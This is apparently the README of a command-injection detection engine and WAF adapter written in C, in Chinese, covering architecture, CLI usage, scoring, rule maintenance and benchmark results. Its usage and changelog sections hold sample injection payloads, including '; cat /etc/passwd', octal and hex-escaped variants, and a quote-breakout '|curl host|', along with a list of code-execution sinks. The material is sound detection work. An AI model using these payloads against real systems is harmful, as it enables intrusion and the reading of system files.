# cmdi — 高性能命令注入检测引擎（V3.5.2 流式语义事实层 + 纯命令内核 + WAF 适配层）

针对原始设计文档（`cmdi_v2_shell.md`）的**审查 + 修复 + 分层落地实现 + 评测**。先看结论与缺陷清单：`AUDIT.md`；先看实测指标：`results/report.md`；市场级别与检测效果评估：`ASSESSMENT.md`；后续路线与排期：`ROADMAP.md`。

## 1. 结论速览

| 项目 | 结果 |
| :--- | :--- |
| 原文方案 | 架构可行（流式迷你 Shell 解析 + 2-bit 权重表 + 16×16 邻接矩阵 + 作用域隔离抑制），但缺 437 条规则数据、FPR/TPR 评测、阈值口径与前置契约 |
| 原文实现 | 确认 **18 项缺陷**（P0×2：超长 Token 解析器**死循环 DoS**、128 Token/4096 B **静默截断绕过**；P1×6；P2×10） |
| 同语料对照（292 条，阈值 60） | 原文 demo：TPR **40.6%** / FPR **3.3%** / 1 例死循环 → V3.5.2：TPR **100%（170/170）** / FPR **0.0%（0/122）** / 0 死循环 |
| 困难正常样本（90 条：代码/SQL/日志/URL/中文等） | 误报 **0/90（0.0%）**（修复前 4/90 = 4.4%；`corpus/benign_hard.tsv`） |
| Stage A 语法/方言对抗（35 条全恶意） | 命中 **35/35（100%）**（保留字/赋值/子壳/ANSI-C 八进制/变量拼接/cmd 方言/`-enc` 载荷解码递归） |
| 内存 / 延迟（实测） | 437 条规则独立规则包 `rules/cmdi_rules.blob` **19,088 B（18.64 KiB）**；平均 **~0.40–0.50 µs/eval**（`-O2`，混合长度语料，单线程，≤1 µs 预算；含 V3.5 语义事实层开销） |
| 健壮性 | ASan/UBSan 全语料 + 30 万随机输入 + 规则包加载器随机负向测试通过；自测 **61 条正例 + 7 条规则包完整性**用例通过 |
| 可维护性（V3.5.2） | 405 个 C 函数，**圈复杂度全部 ≤ 16**（`CC>16` 0 个，均值 6.45，最高 16；改造前 37 个超限，最高 56）；同义实现按字符/情形查表分派与公共助手收敛（`LEX_TBL`、`strip_eol`/`split_tsv3`、`scan_hex2`/`scan_oct3` 等） |
| **职责边界** | **引擎库 `libcmdi` 只做命令串检查**（parser + engine + ruleset，零协议依赖）；HTTP 取参/URL·JSON 解码/请求汇总属 WAF 框架层，参考实现在 `waf/cmdi_http.c`（独立 `libcmdi_http.a`），不编入引擎库 |

> 评测为**自建、单标注**语料，用于证明相对原文的修复有效性与缺陷敏感度，不替代上线前用真实流量负样本做的阈值再校准（详见 `AUDIT.md` §3 局限）。

## 2. 权责分离（落地形态）

上一版把引擎、规则数据、CLI/基准塞在一个编译单元里，只适合审阅，不适合交付。本版按以下边界拆分：

| 职责 | 位置 | 约束 |
| :--- | :--- | :--- |
| **公共 API** | `include/cmdi.h` | 仅暴露不透明句柄、状态码、结果结构（含 `syntax` 诊断位图）；不暴露规则布局 |
| **文法解析器** | `src/cmdi_parser.c` + `src/cmdi_parser.h` | 手写词法状态机 + 递归下降（`script → list → pipeline → simple`）；只产出语义回调事件，**不计分、不感知规则**；零 malloc |
| **检测引擎** | `src/cmdi_engine.c` + `src/cmdi_classify.c` + `src/cmdi_decode.c`（私有契约 `src/cmdi_eval.h`） | 职责按内聚拆分：`engine` = 求值状态机/事件回调/结算与评分；`classify` = 词级分类与判据（归一化、参数类型、未知命令证据、代码执行原语、局部抑制）；`decode` = 混淆解码（base64/UTF-16LE、`\xHH`/`\NNN`/`\uHHHH`、元字符扫）。**不读文件、不 `malloc`**；规则经 `cmdi_rs_lookup()` 只读查询 |
| **规则集** | `src/cmdi_ruleset.c` | 二进制规则包（Flat Binary Blob v3）的加载、CRC32/布局/内容/特性位校验、命令查表；**不含检测逻辑** |
| **WAF 适配层（可选）** | `waf/cmdi_http.c` + `include/cmdi_http.h` → `libcmdi_http.a` | **属于 WAF 框架侧，不属于引擎库**：原始 HTTP/1.x 请求取参（path/query/form/JSON/multipart/cookie/header）、有界 URL/`\uXXXX`/base64 解码、逐值调用 `cmdi_eval` 汇总最高分；上层可替换为自有 HTTP 解析器直接调用引擎 |
| **规则文件** | `rules/rules.yaml`（源）+ `rules/cmdi_rules.blob`（编译产物） | 独立于引擎二进制维护与分发；运行期加载，支持热更新 |
| **规则编译器** | `tools/rulec.py` | 校验 YAML（唯一性/总数 437/字段/权重）→ 构造哈希槽 + 字符串池 + 头部（LUT/邻接矩阵/`feat_flags`/`syntax_params`）→ 写 CRC32；`--check` 供 CI 校验一致性 |
| **CLI 工具** | `src/cmdi_cli.c` | 独立可执行，链接 `libcmdi.a`（`--http` 演示模式另链 `libcmdi_http.a`）；不属于引擎库；自测模式只保留通用执行器，**用例数据在 `rules/selftest.tsv`**（运行期加载） |

构建产物：`build/libcmdi.a` / `libcmdi.{dylib,so}`（**仅 parser + engine + ruleset，零 HTTP 依赖、无规则数据**）、`build/libcmdi_http.a`（可选 WAF 适配层）、`build/cmdi`（CLI）、`build/cmdi_wafd`（参考服务）；部署时只需引擎库 + 规则包（需要参考 HTTP 适配时再加 `libcmdi_http.a`）。

## 3. 目录结构

```
cmdi/
├── include/
│   ├── cmdi.h            # 引擎公共 API（纯命令检查：load_file/load_memory/eval/info/free）+ CMDI_SYN_* 诊断位
│   └── cmdi_http.h          # WAF 适配层 API（HTTP/1.x 取参与解码，可选，不属于引擎库）
├── src/
│   ├── cmdi_internal.h      # 引擎↔规则集内部契约：规则包头部(308B, v3)/槽位(16B)布局、feat/syntax 参数
│   ├── cmdi_util.h          # 共享字节工具（内联，非公共 API）：ASCII 小写、hex/base64 数字值、CI 相等/子串/后缀匹配
│   ├── cmdi_parser.h        # 文法解析器公共契约：词标志 CMP_WF_*、重定向 CMP_RD_*、CmdiParserOps 回调
│   ├── cmdi_parser.c        # 词法状态机 + 递归下降（Shell 核心子集 + cmd/PowerShell 方言），零 malloc
│   ├── cmdi_eval.h          # 引擎内部契约（私有）：EvalState、热路径内联工具、跨模块分类/解码原型
│   ├── cmdi_engine.c        # 求值引擎（~675 行）：回调驱动状态机、未知命令证据结算、脚本串与载荷递归、评分与引号逃逸重扫
│   ├── cmdi_classify.c      # 词级分类与判据（~320 行）：命令归一化、参数类型、敏感路径/URL、未知命令证据、执行原语
│   ├── cmdi_decode.c        # 混淆解码器（~131 行）：base64/UTF-16LE、反斜杠转义（\xHH/\NNN/\uHHHH）、元字符扫
│   ├── cmdi_ruleset.c       # 规则集：blob 加载、CRC32/布局/内容/特性位校验、命令查表
│   └── cmdi_cli.c           # 独立 CLI（--selftest/--info/-e/-f/-b/--http/--fuzz）
├── waf/
│   └── cmdi_http.c          # WAF 框架侧 HTTP/1.x 上下文适配层（~910 行：取参 + 有界解码 + 逐值 cmdi_eval 汇总）
├── rules/
│   ├── README.md            # 规则源/自测用例格式、编译流程、规则包二进制布局(v3)与校验规则
│   ├── rules.yaml           # 规则源文件（YAML，人维护：437 条命令 × 类别 × 参数权重）
│   ├── cmdi_rules.blob      # 规则编译产物（v3，19,088 B，sha256=05a1cad7aba9e65b；勿手改）
│   └── selftest.tsv         # CLI --selftest 用例数据（44 正例 + 7 规则包完整性；运行期加载，源码不内嵌）
├── tools/
│   ├── rulec.py             # 规则编译器 TSV -> blob(v3)；--check 校验现有 blob 是否过期
│   ├── make_corpus.py       # 生成 corpus/corpus.tsv（170 恶意 / 122 正常，23 个恶意技术族）
│   ├── eval.py              # 基线 vs 修复版对照评测 + 语法对抗集，刷新 results/
│   └── extract_baseline.py  # 从原文 md 逐字抽取 C 代码块 -> baseline/doc_original.inc
├── examples/
│   └── quickstart.c         # 最小集成示例（加载规则包→求值→阈值判定；make example 直接运行）
├── baseline/                # 原文代码（不改，仅对照）
├── corpus/
│   ├── corpus.tsv           # 标注语料（单行转义）
│   ├── syntax_adv.tsv       # Stage A 语法/方言对抗集（35 条，全恶意）
│   └── benign_hard.tsv      # 困难正常样本集（90 条：代码/SQL/日志/URL/中文/文档）
├── results/                 # report.md / metrics.json / base.tsv / fixed.tsv
├── AUDIT.md                 # 审查报告（方案核对、18 项缺陷、证据、修复映射、残余面）
├── ASSESSMENT.md            # 市场级别 / 检测率 / 误报率评估（口径、对照、置信区间、差距）
├── ROADMAP.md               # P0 排期：文法解析（Stage A）→ 第三方基准（Stage B）
├── README.md
└── Makefile
```

## 4. 构建、测试、评测

```bash
cd cmdi
make all            # 生成 rules/cmdi_rules.blob + libcmdi.a/.dylib（引擎）+ libcmdi_http.a（适配层）+ CLI + wafd
make shared         # 引擎共享库（仅导出 CMDI_API，Linux .so / macOS .dylib）
make service        # build/cmdi_wafd HTTP 检测/拦截服务
make bench          # build/blaze_run + build/loadgen
make install        # 安装引擎库/可选适配层/两个头文件/pkg-config/CLI/服务/规则包（PREFIX 可配）
make test           # rulec --check + CLI --selftest + 服务集成测试 tools/test_service.py
make eval           # 基线对照 + 语法对抗 + 困难正常样本评测，刷新 results/
make asan           # ASan/UBSan：自测 + 全语料 + 30 万 fuzz（含规则包加载器）
make example        # 编译并运行最小集成示例 examples/quickstart.c（静态链接引擎库）
make clean
```

CLI（`-r` 指定规则包，默认 `$CMDI_RULES_BLOB` 或 `rules/cmdi_rules.blob`）：

```bash
./build/cmdi -r rules/cmdi_rules.blob --selftest                 # 用例取自 blob 同目录 selftest.tsv
CMDI_SELFTEST_TSV=path/to/selftest.tsv ./build/cmdi -r rules/cmdi_rules.blob --selftest
./build/cmdi --info                                   # 规则集信息（版本/规则数/槽数/blob 大小/CRC）
./build/cmdi -e '127.0.0.1; </etc/passwd c'"'"'a'"'"'t'   # 单条（支持 \n \t \\ 转义）
./build/cmdi -f corpus/corpus.tsv                     # 批量：label tech score level reason cmd
./build/cmdi -f corpus/syntax_adv.tsv                 # 语法/方言对抗集
./build/cmdi -f corpus/benign_hard.tsv                # 困难正常样本（看误报）
./build/cmdi -b corpus/corpus.tsv 300000              # 延迟基准
./build/cmdi --fuzz 300000                            # 随机输入 + 损坏规则包模糊
```

## 5. 输出判级

| 等级 | score | 建议动作 |
| :--- | :--- | :--- |
| `NONE` | 0 | 放行 |
| `LOW` | 1–59 | 记录特征，不拦截（`; cat`/`; ls` 等弱信号落在此档） |
| `MEDIUM` | 60–99 | 告警 / 可选拦截（**默认告警阈值**） |
| `HIGH` | 100–149 | 拦截 |
| `CRITICAL` | ≥150，或 ≥100 且带混淆标记 | 拦截 + 重点审计 |

`reason`：`CMD_ARG_MATRIX_MATCH`、`ADJACENCY_CHAIN_MATCH`、`NESTED_SCRIPT_CHAIN`、`NESTED_SCRIPT_DEPTH_LIMIT`、`REDIRECT_SENSITIVE_PATH`、`ESCAPED_OBFUSCATED_UNKNOWN_CMD`、`VARIABLE_COMMAND`、`ENCODED_POWERSHELL_COMMAND`、`DECODED_ENCODED_COMMAND`、`SUBSHELL_DEPTH_OVERFLOW`、`QUOTE_BREAKOUT_CONTEXT`、`CODE_EXEC_SINK`、`UNKNOWN_CMD_SENSITIVE_ARG`、`UNKNOWN_CMD_STANDALONE_ARG`、`UNKNOWN_CMD_SCRIPT_ARG`、`ESCAPE_DECODED_COMMAND`、`HERESTRING_SCRIPT`、`HEREDOC_SCRIPT`、`QUOTED_SHELL_STRING`、`SEMANTIC_DOWNLOAD_LAND`、`SEMANTIC_DOWNLOAD_EXEC_LAND`、`SEMANTIC_DOWNLOAD_SYS_TARGET`、`PIPE_LITERAL_SCRIPT`。

`syntax`（`CMDI_SYN_*`，诊断位图，不直接决定分值）：`KEYWORD`（复合语句保留字）、`ASSIGN`（赋值前缀）、`ANSI_DECODE`（`$'...'` 还原）、`VAR_SPLICE`（变量拼接还原）、`VAR_CMD`（变量命令 + 敏感参数）、`WIN_VAR`（`%VAR%`/`!VAR!`）、`BASE64`（`-enc` 载荷及管道 base64 解码还原）、`DECODE_DEPTH`（解码深度触顶）、`UNKNOWN_CMD`（规则表外命令 + 敏感实参证据）、`ESCAPE_DECODE`（`printf '\NNN'`/`echo -e "\xHH"` 运行期转义构造还原）、`VAR_EXPAND`（变量常量传播还原）、`HEX_DECODE`（`xxd -r` 十六进制管道还原）。

## 6. 集成方式（WAF 框架调用引擎库；HTTP 适配层可选）

**边界契约**：`libcmdi` 的输入是**单条待检查文本**（通常是 WAF 已提取并解码完成的参数值/命令串），
输出是风险分与原因；HTTP 请求解析、取参、URL/JSON/Unicode/压缩解码、参数白名单均属 WAF 框架职责。
如不想自行取参，可选用 `waf/cmdi_http.c` 编译出的 `libcmdi_http.a`（API 见 `include/cmdi_http.h`）。

```c
#include <cmdi.h>   /* 编译链接 build/libcmdi.a */

static cmdi_ruleset_t *g_rs; /* 启动时加载，只读，可跨线程共享 */

int waf_init(const char *blob_path) {
    cmdi_status_t st = cmdi_ruleset_load_file(blob_path, &g_rs);
    if (st != CMDI_OK) {
        /* fail-closed：规则包损坏/版本不符时不要带着空规则启动 */
        log_error("rules blob %s rejected: %s", blob_path, cmdi_status_str(st));
        return -1;
    }
    return 0;
}

int waf_check_param(const char *decoded_value, size_t len) {
    cmdi_result_t r;
    cmdi_eval(g_rs, decoded_value, len, &r);   /* 零 malloc，无锁，平均 ~0.27 μs */
    if (r.score >= 100) return 2;              /* 拦截 */
    if (r.score >= 60)  return 1;              /* 告警 */
    return 0;
}

void waf_fini(void) { cmdi_ruleset_free(g_rs); }
```

完整可运行示例见 `examples/quickstart.c`（`make example` 直接编译运行）：

```bash
# 方式 A：静态库（最简单，无运行期依赖）
cc -std=c11 -Iinclude examples/quickstart.c build/libcmdi.a -o quickstart
./quickstart rules/cmdi_rules.blob

# 方式 B：安装后使用 pkg-config（make install PREFIX=... 生成 cmdi.pc；macOS 动态库需 rpath）
cc -std=c11 $(pkg-config --cflags cmdi) examples/quickstart.c \
   $(pkg-config --libs cmdi) -Wl,-rpath,$PREFIX/lib -o quickstart

# 方式 C：共享库 + 手动路径（Linux 运行期可用 LD_LIBRARY_PATH 或 ldconfig）
cc -std=c11 -I$PREFIX/include examples/quickstart.c -L$PREFIX/lib -lcmdi -o quickstart
```

- **阈值策略**：引擎只返回 `score` / `level`，不内置放行/拦截动作；默认口径为 `score >= 60` 告警、`score >= 100` 拦截（0 分 NONE 直接放行），调用方按业务风险自行选定阈值。

- **规则热更新**：加载新 blob 得到新 `cmdi_ruleset_t *`，原子交换指针，旧句柄在所有在途请求结束后 `cmdi_ruleset_free`。进度期间新请求用新规则，无需重启、无需重编译引擎；`ruleset` 只读且无全局状态。
- **规则包拒绝语义**：`CMDI_ERR_SIZE / MAGIC / VERSION / LAYOUT / CHECKSUM / CONTENT` 均明确返回（v2 旧包按 `VERSION` 拒绝），不在损坏包上继续检测（`cmdi_rs_lookup` 的槽位偏移在加载时已逐项校验）。
- **前置契约（WAF 层）**：① 只做一次归一化解码（URL/表单 `%XX`、`+`→空格 → UTF-8），不做二次解码；② 显式传 `len`，不依赖 `\0` 结尾；③ 单参数 >8 KB 建议上层采样/标记；④ 业务白名单（API 文档字段本身就是命令示例）按参数名/Content-Type 放行。
- **可选参考适配层（`libcmdi_http.a`）**：`cmdi_http_inspect(rs, req, len, opts, &res)` 接收完整 HTTP/1.1 请求，提取 path/query/form/JSON/multipart/cookie/非结构头并做有界解码，逐值调用 `cmdi_eval` 取最高分；与引擎库独立编译、独立安装（`cmdi_http.pc`），替换上层 HTTP 解析器时无需改动引擎库。
- `cmdi_result_t.reason` 为静态字符串；`matched_cmd` 为内联 32 B 副本，不引用规则包内存，结果可跨热更新生命周期保留。

## 7. 规则维护（与引擎解耦）

```bash
# 1) 编辑 rules/rules.yaml（格式见 rules/README.md）
# 2) 重新编译规则包（校验名称唯一/类别合法/总数=437，自动重算 CRC32）
python3 tools/rulec.py                 # -> rules/cmdi_rules.blob
python3 tools/rulec.py --check         # CI：确认 blob 与 TSV 一致（不一致返回 1）
# 3) 回归
make test && make eval
# 4) 部署仅需分发新的 rules/cmdi_rules.blob（引擎二进制不变）
```

- 规则内容（命令名/基础分/类别/参数权重）在 `rules/rules.yaml`；**语法与评分配置**在规则包头：`weight_lut`、邻接矩阵（`tools/rulec.py` 生成）以及 v3 新增的 `feat_flags`（`CMDI_FEAT_*` 特性开关）与 `syntax_params`（未知混淆命令分/重定向基础分/`-enc` 判定分/解码深度）；引擎只负责解释，不含硬编码规则。
- 增删规则超过 437 条时，需同步修改 `tools/rulec.py` 的 `EXPECTED_RULES`（槽数 1024 固定，负载上限 0.7 由编译器强制校验）；规则包格式变更需同时提升 `FORMAT_VERSION`（`rulec.py` 与 `cmdi.h`/`cmdi_internal.h` 三处一致）。
- 自测用例维护：`rules/selftest.tsv`（6 列 TSV：`kind/name/value/min/max/note`，`kind=eval|blob`），改完执行 `make test`；`rulec.py --check` 会校验其格式与去重。测试逻辑（变异+断言）在 CLI，测试数据不在源码中。
- 不改规则、只是接入：直接分发 `rules/cmdi_rules.blob` 与 `build/libcmdi.a`。

## 8. 已知残余面

V3 已覆盖：八进制 ANSI-C（`$'\143\141\164'`）、变量拼命令名（`c${x}at`）、`-enc` base64/UTF-16LE 载荷解码递归、Windows `%var%`/`%var:~i,j%`/`!var!`/`for /f`/`^` 转义、复合语句保留字（`if/for/while/until/case/function`）、赋值前缀与子壳/管道。

仍未覆盖：URL/HTML/Unicode 归一化（在上层，按契约只做一次）、PowerShell 完整语义（插值/调用运算符/子表达式仅按词法与脚本串处理）、参数名与上下文策略、单 Token >511 B 仅保留前缀查表；**规则表外命令仅带普通 URL（无系统路径/临时路径/脚本参数）时不单独计分**（普通 URL 在 CSP/文档/配置文本中过于常见，避免误报）；`here-doc` 仅处理“重定向目标位于行尾”形态（同行后续还有命令的 `<<EOF` 体仍按原词法处理）；`printf/echo -e` 反斜杠构造仅解码 `\xHH`、`\NNN`、`\uHHHH(ASCII)` 且解码后需构成可执行命令串才计分。完整清单与理由见 `AUDIT.md` §5–§6。

## 9. V3.2–V3.5 商用级工程化交付与语义层（2026-12-26～27）

在 L3 检测内核之上补齐商用部署所需的四层能力，规则包指纹：**437 条规则、19,088 B、`checksum=0xb50f85a5`、`sha256=05a1cad7aba9e65b39730c9c0388062c6d25f4c544b0e5dbb573b0e6db2a40d6`**。

### 9.1 HTTP 上下文适配层（`waf/cmdi_http.c` + `include/cmdi_http.h` → `libcmdi_http.a`，**WAF 框架侧，不属于引擎库**）
- 输入完整 HTTP/1.1 请求（请求行+头部+已去分块报文），提取 path/query/form/JSON 字符串/multipart 文本域/cookie/非结构头部（跳过 `host/content-length/transfer-encoding/connection/cookie/sec-fetch-*/sec-ch-ua-*` 等协议头）；
- 每值做有界多层 URL 解码（默认 2 层，上限 3）、`+`→空格、JSON `\uXXXX`（含代理对）与字面量 `\uXXXX` 逃逸再解码；二进制/压缩体（Content-Encoding 非 identity）跳过；
- GraphQL 查询文档排除；无 Content-Type 时 JSON 嗅探；参数/值/体均有界（`max_body=256 KiB`、`max_params=256`、值缓冲 2×4 KiB），**零 malloc**；
- 结果 `cmdi_http_result_t` 给出总分/等级/拦截告警位/最高分参数名/来源/命中命令/解码层数/截断位图。

### 9.2 参考集成服务（`service/cmdi_wafd.c`，非产品化目标）

> 定位：验证引擎库 + WAF 适配层可集成的最小 HTTP 服务与端到端测试夹具。**不作为产品化目标**——TLS、管理鉴权、集群/HA、灰度/旁路、配置编排等不在本项目范围。
- 固定工作线程池 + 有界队列（默认 8 线程/队列 1024，队满 503）；每连接缓冲有界（`max_body + 64 KiB`），`SO_RCVTIMEO/SNDTIMEO` 超时保护；
- 支持 `Content-Length` 与 `Transfer-Encoding: chunked`（有界去分块）请求；拦截返回 403 JSON（含 score/reason/param/cmd），告警透传并可反代到后端（`-b host:port`）；
- 管理面：`GET /metrics`（Prometheus 文本：请求/拦截/告警/错误/耗时直方图/2xx/4xx/5xx/重载次数）、`GET /healthz`（版本/API/规则数/blob 大小/checksum）；
- JSON 行访问日志（`--log`/`--quiet`）；`SIGHUP` 热加载规则（失败保留旧包并计数，日志留痕）；`SIGTERM/SIGINT` 优雅退出（停止 accept → 排空队列 → join → 释放规则）。

```bash
./build/cmdi_wafd -r rules/cmdi_rules.blob -l 127.0.0.1:8080 -b 127.0.0.1:9000 --workers 8
curl -i 'http://127.0.0.1:8080/?q=1%3Bcat%20%2Fetc%2Fpasswd'   # 403, score=125
```

### 9.3 第三方基准（BlazeHTTP 全量，详见 `benchmark/REPORT.md`）
- 33,877 文件（33,219 白 / 658 黑），`benchmark/blaze_run.c` 单线程 ~2.5 s、0 error；
- **阈值 60：白样本误报 0/33,219（0.0000%）**；黑样本 47/658（含多类非本引擎职责攻击）；
- 黑样本按攻击类型分层（V3.3 分类器修正 UA `; Touch` 误匹配 + 嵌套 base64 解码）：**命令注入子集 41 条，命中 41 条 = 100%**；SQLi/XSS/XXE/路径等由对应引擎负责；
- 复现：`BLAZEHTTP_DIR=/tmp/blazehttp bash benchmark/run_bench.sh`。

### 9.4 性能与服务指标（本机 macOS x86_64 `-O2`）
- 引擎单条求值 ~0.5 µs（292 条混合语料，V3.4 实测约 0.44–0.55 µs，受宿主机负载波动）；`benchmark/loadgen.c` 对 wafd（8 线程、c=16、inspect-only、`--quiet`、每请求短连接）：**QPS ≈ 43,400**，p50 166 µs / p99 291 µs；拦截路径 **QPS ≈ 41,400**，p99 236 µs；
- 引擎共享库仅导出 **9 个**核心 `CMDI_API` 符号（`nm -gU build/libcmdi.dylib` 可核，HTTP 适配符号已移至 `libcmdi_http.a`）；`make install` 安装引擎库/可选适配层/两个头文件/两个 pkg-config 文件/CLI/服务/规则包；
- safe-by-default：规则包校验失败拒绝加载（fail-closed），集成测试 15 项 + 自测 61+7 + ASan/UBSan 30 万随机输入 + 10 万 HTTP fuzz 全通过。

### 9.5 V3.3 命令注入召回补齐（BlazeHTTP cmd 41/41 = 100%）

在保持自建集 TPR 167/170、FPR 0/122、困难正常 0/90、BlazeHTTP 白样本误报 0/33,219 不变的前提下，按根因补齐 5 类通用能力（无样本硬编码）：
1. **HTTP 层 base64 载荷变换**（`waf/cmdi_http.c`）：对参数值中长度 ≥16 的 base64 片段（标准/URL 安全、可无填充）解码，解码结果要求 ≥85% 可打印；支持嵌套 2 层解码与 `\uXXXX` 反转义后再扫描（覆盖 `base64(JSON+\uXXXX)`、`base64(base64(payload))`）；栈上缓冲，零 malloc。
2. **裸主机名识别为 URL 类实参**（`src/cmdi_engine.c`）：无 scheme 的域名/主机名（≥2 个标签、末标签字母为主、支持连字符）参与网络命令 U 权重，`nslookup x.domain`、`curl host` 由 40–55 分升至 85–100 分。
3. **空命令替换拼接**（`src/cmdi_parser.c`）：词内空反引号与空 `$()` 不截断词，`wh``oami` 还原为 `whoami`（按引号拼接类混淆处理）。
4. **引号逃逸重扫**（`src/cmdi_engine.c`）：顶层 `cmdi_eval` 对“引号后（可隔空白）紧跟 `;` `|` `&` 反引号或 `$(`”的位置按已转义上下文重扫后缀，覆盖 `aaaa'|curl host|'` 型跳出应用包裹的注入（原因码 `QUOTE_BREAKOUT_CONTEXT`）。
5. **代码执行原语方法式调用**（`src/cmdi_engine.c`）：`io.popen` / `os.system` / `os.execute` / `child_process.exec` / `shell_exec` / `proc_open` / `passthru` 等出现在任意词位按 `CODE_EXEC_SINK` 计 70 分（覆盖 APISIX Lua `io.popen(args.cmd,'r')` 一类）。
- 基准侧修正：`classify_blacks.py` 的 `sep_cmd` 改为小写命令名匹配（消除 IE UA `Touch;` 误命中把 3 条非命令样本错归 cmd），并支持嵌套 base64 解码后再归类；命令注入子集 39→41（移出 3 条 base64 包裹的 path/xxe/other，纳入 5 条深层混淆的真实命令注入）。
- 阈值 60 结果：**cmd 41/41 = 100%**、白样本误报 **0/33,219**；黑样本总命中 32→46/658；自建集与 ASan/fuzz（30 万 + 10 万 HTTP fuzz）全部通过。

### 9.6 V3.4 职责边界收敛 + 检测语义/覆盖边界补强（2026-12-26）
版本 **3.4.1（API 4）**；规则包不变（437 条 / 19,088 B / `checksum=0xb50f85a5` / `sha256=05a1cad7...`）。

**A. 明确边界：引擎只做命令检查，HTTP 归 WAF 框架**
- `src/cmdi_http.c` → `waf/cmdi_http.c`，公共声明从 `cmdi.h` 拆出为独立的 `include/cmdi_http.h`，单独编译为 `libcmdi_http.a`；`libcmdi.a` / `libcmdi.{dylib,so}` 仅保留 parser + engine + ruleset，**零 HTTP 依赖**，共享库导出符号由 12 个收敛为 9 个核心 API。
- `cmdi_wafd`、CLI（`--http`/`--fuzz-http` 演示模式）、`blaze_run` 显式链接两个库；`make install` 同步安装两个头文件、两个静态库与 `cmdi.pc` / `cmdi_http.pc`（后者 `Requires: cmdi`）；WAF 框架可放弃 `libcmdi_http`，用自有 HTTP 解析器取参后直接调用 `cmdi_eval`。
- 文档口径统一：README §1/§2/§6/§8/§9、ASSESSMENT、ROADMAP、benchmark/REPORT 均写明“协议/HTTP 上下文属 WAF 框架层、引擎只检查命令串”。

**B. 检测语义与覆盖边界补强（通用规则，无样本硬编码）**
1. **未知命令补盲（`UNKNOWN_CMD_*`）**：规则表外命令不再一律 0 分——在已执行上下文（分隔符/管道/子壳/命令替换/嵌套脚本后）且携带**干净的系统敏感路径**（`/etc/passwd`、`/bin/sh`、`C:\Windows\...`，排除 `ExePath=\Windows` 类赋值片段）计 **100 分**；携带 `/tmp`、`/var/tmp`、`/dev/shm` 可写路径或 http(s) 可执行扩展名 URL 计 **65 分**；未知命令名须形如命令名（字母数字/`-`/`_`/路径，排除 YAML 键 `host:`、代码成员 `response.body_string.contains`、`![]` 等）；孤立首命令只记 50 分 LOW 弱证据；`-c/-e/--command` 等开关后的参数按嵌套脚本递归（`UNKNOWN_CMD_SCRIPT_ARG`）。
2. **运行期转义构造还原（`ESCAPE_DECODED_COMMAND`）**：参数中的 `\xHH`、`\NNN`（1–3 位八进制）、`\uHHHH` 反斜杠转义解码（要求 ≥85% 可打印），解码文本构成可执行命令串时递归求值（覆盖 `printf '\143\141\164 /etc/passwd'`、`echo -e "\x63\x61\x74 /etc/passwd"`、`printf "%b" ...`）。
3. **here-string / heredoc 脚本递归（`HERESTRING_SCRIPT` / `HEREDOC_SCRIPT`）**：解释器（sh/bash/python/...）的 `<<<` 目标与 `<<EOF` 体按 stdin 脚本递归求值；`cat <<EOF` 等非解释器数据体不再被当成顶层命令解析（同时修复原 `arm_heredoc` 在非空体时未生效、导致 heredoc 正文被逐行求值的边界缺陷与误报面）。
4. **误报约束**：普通 URL 不再单独作为未知命令证据（CSP `script-src https://...`、Markdown 链接等曾使白样本误报 97 条）；收紧后 BlazeHTTP 白样本阈值 60 误报回到 **0/33,219**（阈值 40 的 109 条不变），困难正常 0/90，自建 292 语料 TPR **167/170**、FPR **0/122**，语法对抗 35/35，命令注入子集 **41/41 = 100%**。
5. **回归**：`rules/selftest.tsv` 扩至 **38 条正例 + 7 条规则包完整性**（新增未知命令/转义构造/here-string/heredoc 数据与脚本 9 条）；`tools/test_service.py` 15 项（新增未知命令敏感路径端到端拦截）；`make test` / `make eval` / `make asan`（ASan/UBSan + 30 万 fuzz + 10 万 HTTP fuzz）全部通过。

**C. 引擎按内聚拆分（可维护性，行为不变）**
- `src/cmdi_engine.c` 由 1,213 行降至 ~674 行，只保留求值状态机与评分；词分类/判据移入 `src/cmdi_classify.c`（~345 行），解码器移入 `src/cmdi_decode.c`（~148 行），跨模块契约集中在私有头 `src/cmdi_eval.h`（~98 行：`EvalState`、热路径内联工具、分类/解码原型与声明）。
- 两处重复的“引号内嵌 shell 片段递归”合并为 `try_quoted_shell_fragment()`；`url_has_exec_ext` 前置消除前向声明；`cmdi_engine.c` 不再 `#include <ctype.h>` 之外直接碰分类/解码细节。
- 行为零变化：自建 292 语料 TPR **167/170**、FPR **0/122**、困难正常 **0/90**、语法对抗 **35/35**、BlazeHTTP 阈值 60 白样本误报 **0/33,219**、命令注入子集 **41/41**、阈值 40 白样本 109 条均与拆分前一致；延迟约 0.46 µs/eval（拆分前 0.53 µs，同量级）；`make test`（selftest 38+7 + 服务 15 项）、`make asan`（30 万 + 10 万 fuzz）通过；共享库导出仍为 9 个 `CMDI_API` 符号。

**D. 代码复用收敛（单一实现，行为不变）**
- **字节小工具单一来源** `src/cmdi_util.h`（头文件内联，不增导出符号）：`cmdi_ascii_lower` / `cmdi_hexval` / `cmdi_b64val` / `cmdi_ci_find`。引擎侧 parser（ANSI-C 十六进制）、decoder（`\xHH`/base64）、classify（大小写折叠、`ci_contains`）与 WAF 适配层 `waf/cmdi_http.c`（取参解码、十六进制、base64、`find_ci`）全部复用；删除原先分散的 6 份重复实现（`hexv`×3、`lower_ch`×2、`b64_val`×2、`ci_contains`/`find_ci` 各一份）。
- **执行原语名称表单一来源**：`CMDI_EXEC_SINKS[5]`（名称 + 是否允许裸函数名）定义于 `cmdi_classify.c`，`is_code_exec_sink()` 的裸函数名识别、引擎方法式调用解析、`expects_script_first_arg()` 首参脚本判定共用，消除 3 处重复字面量列表。
- **HTTP 报文头解析统一**：WAF 适配层新增 `cmdi_http_head_end` / `cmdi_http_request_line` / `cmdi_http_header`（`include/cmdi_http.h`），`cmdi_http_inspect` 与参考服务 `cmdi_wafd` 共用同一请求行/头部/空行解析；`cmdi_wafd.c` 删除自带的 `find_hdr_end` / `find_header` / `parse_request_line` 三份重复解析（-43 行）。
- **规则 schema 跨语言去重**：`tools/rulec.py` 不再硬编码 `MAGIC` / `FORMAT_VERSION` / `FEAT_FLAGS` / `CAT*` / `ARG*`，改为直接从 `include/cmdi.h` 与 `src/cmdi_internal.h` 解析；仅保留编译进规则包头的策略数据（`WEIGHT_LUT` / `ADJ` / `SYNTAX_PARAMS`）在 Python 侧。生成的 `cmdi_rules.blob` 逐字节一致（`crc32=0xb50f85a5`、`sha256=05a1cad7...`）。
- **CLI 输入转义解码加固**：`src/cmdi_cli.c` 的 `decode_escapes()` 统一做容量检查（写入前预留 NUL），修复长输入截断时可能的 1 字节越界与转义分支未检查容量的隐患。
